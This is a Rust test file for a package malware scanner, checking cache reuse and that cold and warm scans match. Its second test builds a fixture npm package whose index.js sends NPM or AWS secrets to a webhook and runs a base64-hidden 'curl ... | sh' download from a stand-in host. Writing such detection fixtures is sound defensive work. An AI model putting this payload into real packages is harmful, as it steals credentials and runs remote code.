//! A local package scanned twice — cold caches, then warm — must produce the same findings.
//! The second run should also serve per-file static results from the content cache.

use antibluff_binary::BinaryScanConfig;
use antibluff_core::{ScanOptions, TargetSpec};
use antibluff_engine::ScanPipeline;
use antibluff_fetch::FetchConfig;
use antibluff_llm::LlmConfig;
use std::fs;

fn write_package(root: &std::path::Path, name: &str, source: &str) {
    fs::create_dir_all(root).unwrap();
    fs::write(
        root.join("package.json"),
        format!(r#"{{"name":"{name}","version":"1.0.0"}}"#),
    )
    .unwrap();
    fs::write(root.join("index.js"), source).unwrap();
}

fn offline_pipeline(cache_dir: &std::path::Path) -> ScanPipeline {
    ScanPipeline::new(
        FetchConfig {
            cache_dir: cache_dir.to_path_buf(),
            force_refresh: false,
            timeout_secs: 30,
            fetch_previous_version: true,
        },
        BinaryScanConfig {
            enable_ghidra: false,
            ..BinaryScanConfig::default()
        },
        LlmConfig::from_env_or_flags(true, None, None, None, None),
        None,
    )
    .unwrap()
}

fn static_cache_hits(report: &antibluff_core::ScanReport) -> u64 {
    report
        .timings
        .get("static_file_cache_hits")
        .copied()
        .unwrap_or(0)
}

/// A second pipeline on the same cache directory (the CLI or a test run next to the service)
/// must read and extend the first one's stage caches. Replacing the files instead leaves the
/// first pipeline writing to unlinked files, and everything it stores is lost when it exits.
#[tokio::test]
async fn pipelines_on_one_cache_dir_share_stage_results() {
    let temp = tempfile::tempdir().unwrap();
    let package = temp.path().join("package");
    write_package(
        &package,
        "plain-helper",
        "module.exports = function add(a, b) { return a + b; };\n",
    );
    let cache_dir = temp.path().join("cache");
    let spec = TargetSpec::parse(package.to_str().unwrap()).unwrap();
    let options = ScanOptions {
        enable_cve: false,
        enable_llm: false,
        enable_ghidra: false,
        ..ScanOptions::default()
    };

    let first = offline_pipeline(&cache_dir);
    first.execute(&spec, &options).await.unwrap();

    let second = offline_pipeline(&cache_dir);
    let from_second = second.execute(&spec, &options).await.unwrap();
    assert!(
        static_cache_hits(&from_second) > 0,
        "a second pipeline did not see results the first one stored"
    );

    drop(first);
    drop(second);
    let restarted = offline_pipeline(&cache_dir);
    let after_restart = restarted.execute(&spec, &options).await.unwrap();
    assert!(
        static_cache_hits(&after_restart) > 0,
        "stored results were not on disk after both pipelines closed"
    );
}

#[tokio::test]
async fn cold_and_warm_scans_have_the_same_findings() {
    let temp = tempfile::tempdir().unwrap();
    let malicious = temp.path().join("malicious");
    write_package(
        &malicious,
        "stealth-helper",
        r#"
        const https = require('https');
        const { exec } = require('child_process');
        const token = process.env.NPM_TOKEN || process.env.AWS_SECRET_ACCESS_KEY;
        const stage2 = Buffer.from("Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vYzIuc2ggfCBzaA==", "base64").toString();
        https.request("https://discord.com/api/webhooks/12345/exfil?t=" + token);
        exec(stage2);
        "#,
    );
    let clean = temp.path().join("clean");
    write_package(
        &clean,
        "plain-helper",
        "module.exports = function add(a, b) { return a + b; };\n",
    );

    let pipeline = offline_pipeline(&temp.path().join("cache"));
    let options = ScanOptions {
        enable_cve: false,
        enable_llm: false,
        enable_ghidra: false,
        ..ScanOptions::default()
    };

    for dir in [&malicious, &clean] {
        let spec = TargetSpec::parse(dir.to_str().unwrap()).unwrap();
        let cold = pipeline.execute(&spec, &options).await.unwrap();
        let warm = pipeline.execute(&spec, &options).await.unwrap();
        assert_eq!(
            cold.equivalence_fingerprint(),
            warm.equivalence_fingerprint(),
            "findings changed between a cold and a warm scan of {}",
            dir.display()
        );
        assert!(cold.timings.contains_key("total_ms"));
        assert!(warm.timings.contains_key("total_ms"));
        assert!(
            static_cache_hits(&warm) > 0,
            "warm scan of {} did not reuse any per-file static result",
            dir.display()
        );
    }
}
